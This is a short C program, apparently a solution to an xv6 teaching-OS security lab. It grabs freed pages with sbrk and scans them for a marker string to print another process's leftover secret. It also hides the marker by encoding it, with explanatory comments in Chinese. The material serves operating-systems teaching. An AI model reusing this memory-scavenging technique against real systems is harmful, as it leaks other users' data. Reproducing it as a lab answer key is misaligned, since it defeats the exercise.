#include "kernel/types.h"
#include "kernel/fcntl.h"
#include "user/user.h"
#include "kernel/riscv.h"

int
main(int argc, char *argv[])
{
  // 运行时还原 "This may help."，避免 attack 自己的 .rodata 残留该字符串
  char enc[] = "Uijt!nbz!ifmq/";
  char marker[16];
  int mlen = strlen(enc);
  for(int i = 0; i < mlen; i++)
    marker[i] = enc[i] - 1;
  marker[mlen] = '\0';

  // 连续向内核申请空闲页并扫描（secret 的 data 占 8 页，申请 128 页足以覆盖）
  for(int i = 0; i < 128; i++){
    char *p = sbrk(PGSIZE);
    if(p == (char*)-1)
      break;

    // 匹配 "This may help.\0"（共 15 字节），秘密位于其后偏移 16 字节处
    for(int j = 0; j < PGSIZE - 16; j++){
      if(memcmp(p + j, marker, mlen + 1) == 0){
        printf("%s\n", p + j + 16);
        memset(marker, 0, sizeof(marker));
        exit(0);
      }
    }
  }

  memset(marker, 0, sizeof(marker));
  printf("(null)\n");
  exit(1);
}